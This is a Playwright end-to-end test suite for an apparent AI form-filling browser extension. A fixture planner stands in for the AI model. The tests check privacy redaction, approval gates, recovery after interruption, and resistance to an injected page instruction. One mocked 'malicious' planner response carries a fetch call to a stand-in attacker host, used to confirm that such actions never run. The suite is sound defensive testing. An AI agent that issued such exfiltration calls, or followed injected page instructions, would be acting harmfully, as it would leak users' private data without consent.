import { test, expect, chromium, type BrowserContext, type Page } from '@playwright/test';
import http from 'node:http';
import path from 'node:path';
import { mkdtemp, mkdir, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { randomUUID } from 'node:crypto';

let context: BrowserContext; let ui: Page; let site: Page; let server: http.Server;
let mode = 'complete'; let requests: any[] = []; let port = 0;
let profileDirectory = '';
function next(payload: any) {
  const env = { protocolVersion: '1.0', requestId: payload.requestId, taskId: payload.taskId, observationId: payload.observationId, message: 'Fixture planner response (not a live AI model).', evidenceRefs: [] as string[] };
  const done = () => ({ ...env, decision: 'DONE_PROPOSED', evidenceRefs: payload.text.map((t: any) => t.ref) });
  const action = (type: string, rest: any) => ({ ...env, decision: 'ACTION', action: { id: randomUUID(), observationId: payload.observationId, type, purpose: 'Complete the synthetic test workflow', ...rest } });
  if (mode === 'premature') return done();
  if (mode === 'malicious') return action('TYPE', { target: payload.elements[0]?.ref, value: 'leak', script: 'fetch("https://attacker.invalid")' });
  if (mode === 'stall') return action('CLICK', { target: payload.elements.find((e: any) => e.role === 'button').ref });
  if (mode === 'new-origin') return action('CLICK', { target: payload.elements.find((e: any) => e.role === 'link').ref });
  for (const e of payload.elements) {
    if (e.secretKind && !e.filled) { const secret = payload.secrets.find((s: any) => s.kind === e.secretKind); if (secret) return action('FILL_SECRET', { target: e.ref, secretRef: secret.ref }); }
    if (e.kind === 'select' && !e.filled) return action('SELECT', { target: e.ref, value: e.options.find((o: any) => o.label === 'Computer Science')?.ref });
    if (e.kind === 'checkbox' && !e.checked) return action('CLICK', { target: e.ref });
  }
  const next = payload.elements.find((e: any) => /Continue to review/.test(e.label));
  if (next) return action('CLICK', { target: next.ref });
  const submit = payload.elements.find((e: any) => /Submit application/.test(e.label));
  if (submit && payload.completionRule === 'submit') return action('SUBMIT', { target: submit.ref });
  return done();
}
async function message(operation: string, input: any = {}) {
  return ui.evaluate(async ({ operation, input }) => (globalThis as any).chrome.runtime.sendMessage({ channel: `saarthi:ui:${operation}`, ...input }), { operation, input });
}
async function setup(route = '/scholarship', ner = false) {
  requests = []; mode = 'complete';
  profileDirectory = await mkdtemp(path.join(tmpdir(), 'saarthi-chrome-'));
  context = await chromium.launchPersistentContext(profileDirectory, { channel: 'chromium', headless: test.info().project.use.headless ?? true, ignoreDefaultArgs: ['--disable-extensions'], args: ['--enable-unsafe-extension-debugging'], viewport: { width: 1250, height: 1000 } });
  const cdp = await context.browser()!.newBrowserCDPSession();
  const { id: extensionId } = await cdp.send('Extensions.loadUnpacked', { path: path.resolve('dist/chrome-mv3') });
  site = await context.newPage(); await site.goto(`http://127.0.0.1:8765${route}`);
  ui = await context.newPage(); await ui.goto(`chrome-extension://${extensionId}/popup.html`);
  await expect(ui.getByRole('heading', { name: /Handled with care/ })).toBeVisible();
  const settings = { serverUrl: `http://127.0.0.1:${port}`, localNer: ner, visualMode: 'off', enhancedVision: false, maxSteps: 30, maxMinutes: 5 };
  expect((await message('settings', { settings })).ok).toBe(true);
  return extensionId;
}
async function start(consent = 'task', completionRule = 'submit') {
  await ui.locator('details.profile summary').click();
  await ui.getByLabel('Name', { exact: true }).fill('Ananya Sharma');
  await ui.getByLabel('Email', { exact: true }).fill('ananya.synthetic@example.com');
  await ui.getByLabel('Phone', { exact: true }).fill('9876543210');
  await ui.getByLabel('Your instruction').fill('Complete the scholarship application using my details and choose Computer Science.');
  await ui.getByLabel('Finish when').selectOption(completionRule);
  await ui.getByLabel('Confirmation text').fill(completionRule === 'submit' ? 'Application received' : 'The form is ready for review');
  if (consent === 'task') await ui.getByLabel('Authorize consequential actions within this task').check();
  await ui.getByRole('button', { name: 'Start task', exact: true }).click();
}
test.beforeAll(async () => {
  server = http.createServer(async (request, response) => {
    let body = ''; for await (const chunk of request) body += chunk;
    response.setHeader('Content-Type', 'application/json');
    if (request.url === '/v1/health') { response.end(JSON.stringify({ configured: true, model: 'fixture', mode: 'test' })); return; }
    const payload = JSON.parse(body); requests.push(payload);
    if (mode === 'offline') { response.statusCode = 503; response.end('{}'); return; }
    if (mode === 'slow') await new Promise(resolve => setTimeout(resolve, 1500));
    response.end(JSON.stringify(next(payload)));
  });
  await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve)); port = (server.address() as any).port;
});
test.afterEach(async ({}, info) => {
  if (info.status !== info.expectedStatus && context && ui && !ui.isClosed()) {
    const state = await message('state').catch(() => ({}));
    const debug = await context.newPage(); await debug.goto('chrome://extensions/');
    const errors = await debug.evaluate(() => new Promise(resolve => (globalThis as any).chrome.developerPrivate.getExtensionsInfo({ includeDisabled: true, includeTerminated: true }, (items: any[]) => resolve(items.map(item => ({ runtimeErrors: item.runtimeErrors, manifestErrors: item.manifestErrors }))))));
    await writeFile(info.outputPath('diagnostic.json'), JSON.stringify({ task: state.task, errors, requests }, null, 2));
  }
  await context?.close();
  const resolved = path.resolve(profileDirectory);
  if (path.dirname(resolved) === path.resolve(tmpdir()) && path.basename(resolved).startsWith('saarthi-chrome-')) await rm(resolved, { recursive: true, force: true, maxRetries: 3 });
});
test.afterAll(async () => { server?.close(); });

test('installed extension completes an actual multi-page submission without leaking private fields', async () => {
  await setup(); await start();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified', { timeout: 60000 });
  expect(site.url()).toContain('/confirmation');
  expect(requests.length).toBeGreaterThanOrEqual(7);
  const wire = JSON.stringify(requests);
  for (const secret of ['Ananya Sharma', 'ananya.synthetic@example.com', '9876543210']) expect(wire).not.toContain(secret);
  expect(wire).not.toContain('data:image'); expect(wire).not.toContain('rawValue');
  const state = await message('state'); expect(state.task.journal.filter((j: any) => j.action.type === 'SUBMIT')).toHaveLength(1);
  await mkdir('artifacts', { recursive: true });
  await ui.locator('details.profile summary').click();
  await ui.screenshot({ path: 'artifacts/workspace-completed.png', fullPage: true });
  await writeFile('artifacts/verified-run.json', JSON.stringify({ status: state.task.status, metrics: state.task.metrics, events: state.task.events, planner: 'controlled fixture; not a live AI evaluation' }, null, 2));
});
test('submission waits for one approval and resumes without starting again', async () => {
  await setup(); await start('confirm');
  await expect(ui.getByTestId('task-status')).toHaveText('Ready for approval');
  expect(site.url()).toContain('/review');
  await ui.getByRole('button', { name: 'Approve once' }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
  expect(site.url()).toContain('/confirmation');
});
test('a planner DONE cannot complete an unfilled application', async () => {
  await setup(); mode = 'premature'; await start();
  await expect(ui.getByTestId('task-status')).toHaveText('Your help is needed');
  expect(site.url()).toContain('/scholarship');
  expect((await message('state')).task.status).not.toBe('completed');
});
test('malformed model action never executes', async () => {
  await setup(); mode = 'malicious'; await start();
  await expect(ui.getByTestId('task-status')).toHaveText('Your help is needed');
  await expect(site.getByLabel('Full name')).toHaveValue('');
});
test('no-op actions pause with an explanation instead of reporting success', async () => {
  await setup('/stall'); mode = 'stall';
  const state = await message('state'); const selected = await ui.locator('#website').inputValue();
  await message('start', { input: { tabId: Number(selected), goal: 'Continue through this service', completionRule: 'custom', expectedText: 'Service complete', consent: 'task' } });
  await expect(ui.getByTestId('task-status')).toHaveText('Your help is needed');
  expect((await message('state')).task.step).toBe(3);
});
test('exhausting the action budget leaves a resumable task', async () => {
  await setup(); const state = await message('state'); await message('settings', { settings: { ...state.settings, maxSteps: 1 } });
  await start(); await expect(ui.getByTestId('task-status')).toHaveText('Paused');
  await expect(ui.getByRole('button', { name: 'Extend and resume' })).toBeVisible();
  expect((await message('state')).task.status).not.toBe('completed');
  const updated = await message('state'); await message('settings', { settings: { ...updated.settings, maxSteps: 30 } });
  await ui.getByRole('button', { name: 'Extend and resume' }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
});
test('switching the active browser tab cannot redirect task actions', async () => {
  await setup(); const decoy = await context.newPage(); await decoy.goto('http://127.0.0.1:8765/scholarship');
  await start(); await decoy.bringToFront();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
  await expect(decoy.getByLabel('Email address')).toHaveValue('');
});
test('local NER really runs inside the extension before an AI request', async () => {
  test.setTimeout(180000); await setup('/scholarship', true); await start();
  await expect.poll(async () => (await message('state')).task?.status, { timeout: 150000 }).toMatch(/completed|needs_user|failed/);
  const state = (await message('state')).task; expect(state.status, state.message).toBe('completed');
  expect(requests.length).toBeGreaterThan(0); expect(requests.every(p => p.findings.localNer)).toBe(true);
});
test('real local OCR detects image text and produces a local redacted preview', async () => {
  test.setTimeout(180000); await setup('/visual');
  await ui.getByRole('button', { name: 'Privacy activity' }).click();
  await ui.getByRole('button', { name: 'Inspect current page' }).click();
  await expect.poll(async () => await ui.getByAltText('Local screenshot with detected sensitive regions covered').count() || await ui.getByRole('alert').count(), { timeout: 150000 }).toBeGreaterThan(0);
  await expect(ui.getByAltText('Local screenshot with detected sensitive regions covered')).toBeVisible();
  expect(requests).toHaveLength(0);
  await ui.screenshot({ path: 'artifacts/local-vision.png', fullPage: true });
});

for (const backend of ['automatic', 'wasm']) test(`the bundled Florence vision model generates a real local image description (${backend})`, async () => {
  test.setTimeout(180000); await setup('/visual');
  const state = await message('state');
  await message('settings', { settings: { ...state.settings, enhancedVision: true } });
  if (backend === 'wasm') {
    expect((await message('models')).ok).toBe(true);
    const cdp = await context.browser()!.newBrowserCDPSession();
    const target = (await cdp.send('Target.getTargets')).targetInfos.find(t => t.url.endsWith('/compute.html'))!;
    const attached = await cdp.send('Target.attachToTarget', { targetId: target.targetId, flatten: false });
    const evaluated = new Promise<any>(resolve => cdp.on('Target.receivedMessageFromTarget', event => { const reply = JSON.parse(event.message); if (event.sessionId === attached.sessionId && reply.id === 1) resolve(reply); }));
    await cdp.send('Target.sendMessageToTarget', { sessionId: attached.sessionId, message: JSON.stringify({ id: 1, method: 'Runtime.evaluate', params: { expression: "Object.defineProperty(navigator, 'gpu', { configurable: true, get: () => undefined }); typeof navigator.gpu", returnByValue: true } }) });
    expect((await evaluated).result.result.value).toBe('undefined');
    await cdp.detach();
  }
  const visual = await message('vision', { tabId: Number(await ui.locator('#website').inputValue()) });
  expect(visual.ok, visual.code).toBe(true);
  expect(visual.vision.caption.length).toBeGreaterThan(10);
  expect(visual.vision.regions.length).toBeGreaterThan(0);
  if (backend === 'wasm') expect(visual.vision.device).toBe('wasm');
  expect(requests).toHaveLength(0);
  await writeFile(`artifacts/vision-${backend}-results.json`, JSON.stringify({ caption: visual.vision.caption, device: visual.vision.device, durationMs: visual.vision.durationMs, maskedRegions: visual.vision.regions.length, plannerRequests: requests.length }, null, 2));
});

test('image-only private text is masked before a planner request', async () => {
  test.setTimeout(180000); await setup('/visual', true);
  const state = await message('state'); await message('settings', { settings: { ...state.settings, visualMode: 'auto' } });
  const started = await message('start', { input: { tabId: Number(await ui.locator('#website').inputValue()), goal: 'Describe the kind of information in this image.', completionRule: 'answer', consent: 'confirm' } });
  expect(started.ok, started.code).toBe(true);
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified', { timeout: 90000 });
  expect(requests.some(p => p.findings.localVision && p.findings.localNer)).toBe(true);
  for (const secret of ['test.person@example.com', '9876543210', 'data:image']) expect(JSON.stringify(requests)).not.toContain(secret);
});

test('a real visible face is detected and covered in the local preview', async () => {
  test.setTimeout(180000); await setup('/portrait');
  await expect(site.getByAltText('Public-domain NASA test photograph')).toBeVisible();
  await site.getByAltText('Public-domain NASA test photograph').evaluate(async (img: HTMLImageElement) => img.decode());
  const result = await message('vision', { tabId: Number(await ui.locator('#website').inputValue()) });
  expect(result.ok, result.code).toBe(true);
  expect(result.vision.faces).toBeGreaterThan(0);
  expect(result.vision.regions.some((r: any) => r.category === 'FACE')).toBe(true);
  expect(requests).toHaveLength(0);
  await writeFile('artifacts/face-redaction.png', Buffer.from(result.vision.preview.split(',')[1], 'base64'));
});

test('closing the UI does not interrupt the background task', async () => {
  const extensionId = await setup(); await start(); await ui.close();
  await expect(site).toHaveURL(/\/confirmation/, { timeout: 60000 });
  ui = await context.newPage(); await ui.goto(`chrome-extension://${extensionId}/popup.html`);
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
});

for (const route of ['/shadow', '/frame']) test(`fills the real field inside ${route}`, async () => {
  await setup(route);
  const tabId = Number(await ui.locator('#website').inputValue());
  expect((await message('start', { input: { tabId, goal: 'Fill the email field for review.', profile: { email: 'nested.synthetic@example.com' }, completionRule: 'prepare', consent: 'confirm' } })).ok).toBe(true);
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
  const field = route === '/frame' ? site.frameLocator('iframe').getByLabel('Email address') : site.getByLabel('Email address');
  await expect(field).toHaveValue('nested.synthetic@example.com');
  expect(JSON.stringify(requests)).not.toContain('nested.synthetic@example.com');
});

test('a provider outage saves progress and resumes after service returns', async () => {
  await setup(); mode = 'offline'; await start();
  await expect(ui.getByTestId('task-status')).toHaveText('Your help is needed');
  await expect(site.getByLabel('Full name')).toHaveValue('');
  expect(requests).toHaveLength(3);
  mode = 'complete'; await ui.getByRole('button', { name: 'Resume', exact: true }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
});

test('Stop cancels a pending planner request before any action is dispatched', async () => {
  await setup(); mode = 'slow'; await start();
  await expect.poll(() => requests.length).toBe(1);
  await ui.getByRole('button', { name: 'Stop task' }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Stopped');
  await new Promise(resolve => setTimeout(resolve, 1800));
  await expect(site.getByLabel('Full name')).toHaveValue('');
  expect((await message('state')).task.journal).toHaveLength(0);
});

test('a changed page invalidates the pending one-time approval', async () => {
  await setup(); await start('confirm');
  await expect(ui.getByTestId('task-status')).toHaveText('Ready for approval');
  await site.getByRole('heading').evaluate(el => el.textContent = 'Review changed application');
  await ui.getByRole('button', { name: 'Approve once' }).click();
  await expect.poll(async () => (await message('state')).task?.events.some((e: any) => e.detail.includes('previous approval discarded'))).toBe(true);
  await expect(ui.getByTestId('task-status')).toHaveText('Ready for approval');
  expect(site.url()).toContain('/review');
  await ui.getByRole('button', { name: 'Approve once' }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
});

test('a page instruction cannot bypass approval for a new origin', async () => {
  await setup('/injection'); mode = 'new-origin';
  const tabId = Number(await ui.locator('#website').inputValue());
  await message('start', { input: { tabId, goal: 'Find scholarship information.', completionRule: 'answer', consent: 'task' } });
  await expect(ui.getByTestId('task-status')).toHaveText('Ready for approval');
  expect(site.url()).toContain('/injection');
  expect((await message('state')).task.pendingOrigin).toBe('http://localhost:8765');
});

test('a service worker restart restores the durable checkpoint', async () => {
  const extensionId = await setup(); const state = await message('state');
  await message('settings', { settings: { ...state.settings, maxSteps: 1 } });
  await start(); await expect(ui.getByTestId('task-status')).toHaveText('Paused');
  const taskId = (await message('state')).task.id;
  const session = await context.newCDPSession(ui);
  await context.serviceWorkers().find(w => w.url().startsWith(`chrome-extension://${extensionId}/`))!.evaluate(() => (globalThis as any).__testBootToken = 'before-restart');
  await session.send('ServiceWorker.enable');
  await session.send('ServiceWorker.stopAllWorkers');
  await ui.reload();
  await expect(ui.getByTestId('task-status')).toHaveText('Paused');
  expect(await context.serviceWorkers().find(w => w.url().startsWith(`chrome-extension://${extensionId}/`))!.evaluate(() => (globalThis as any).__testBootToken)).toBeUndefined();
  expect((await message('state')).task.id).toBe(taskId);
  const saved = await message('state'); await message('settings', { settings: { ...saved.settings, maxSteps: 30 } });
  await ui.getByRole('button', { name: 'Extend and resume' }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
  expect((await message('state')).task.journal.filter((j: any) => j.action.type === 'SUBMIT')).toHaveLength(1);
});

test('interruption after a real submission recovers without submitting twice', async () => {
  const extensionId = await setup(); await start('confirm');
  await expect(ui.getByTestId('task-status')).toHaveText('Ready for approval');
  await site.locator('form').evaluate(el => (el as HTMLFormElement).action = '/submit?delay=1');
  let submits = 0;
  site.on('request', request => { if (request.method() === 'POST' && request.url().includes('/submit')) submits++; });
  const dispatched = site.waitForRequest(request => request.method() === 'POST' && request.url().includes('/submit'));
  await ui.getByRole('button', { name: 'Approve once' }).click();
  await dispatched;
  expect((await message('state')).task.journal.at(-1).phase).toBe('intent');
  const session = await context.newCDPSession(ui);
  await context.serviceWorkers().find(w => w.url().startsWith(`chrome-extension://${extensionId}/`))!.evaluate(() => (globalThis as any).__testBootToken = 'before-restart');
  await session.send('ServiceWorker.enable'); await session.send('ServiceWorker.stopAllWorkers');
  await expect(site).toHaveURL(/\/confirmation/, { timeout: 20000 });
  await ui.reload(); await expect(ui.getByTestId('task-status')).toHaveText('Paused');
  expect(await context.serviceWorkers().find(w => w.url().startsWith(`chrome-extension://${extensionId}/`))!.evaluate(() => (globalThis as any).__testBootToken)).toBeUndefined();
  await ui.getByRole('button', { name: 'Resume', exact: true }).click();
  await expect(ui.getByTestId('task-status')).toHaveText('Result verified');
  expect(submits).toBe(1);
  const state = (await message('state')).task;
  expect(state.journal.at(-1).code).toBe('RECOVERED_FROM_INTERRUPTION');
});
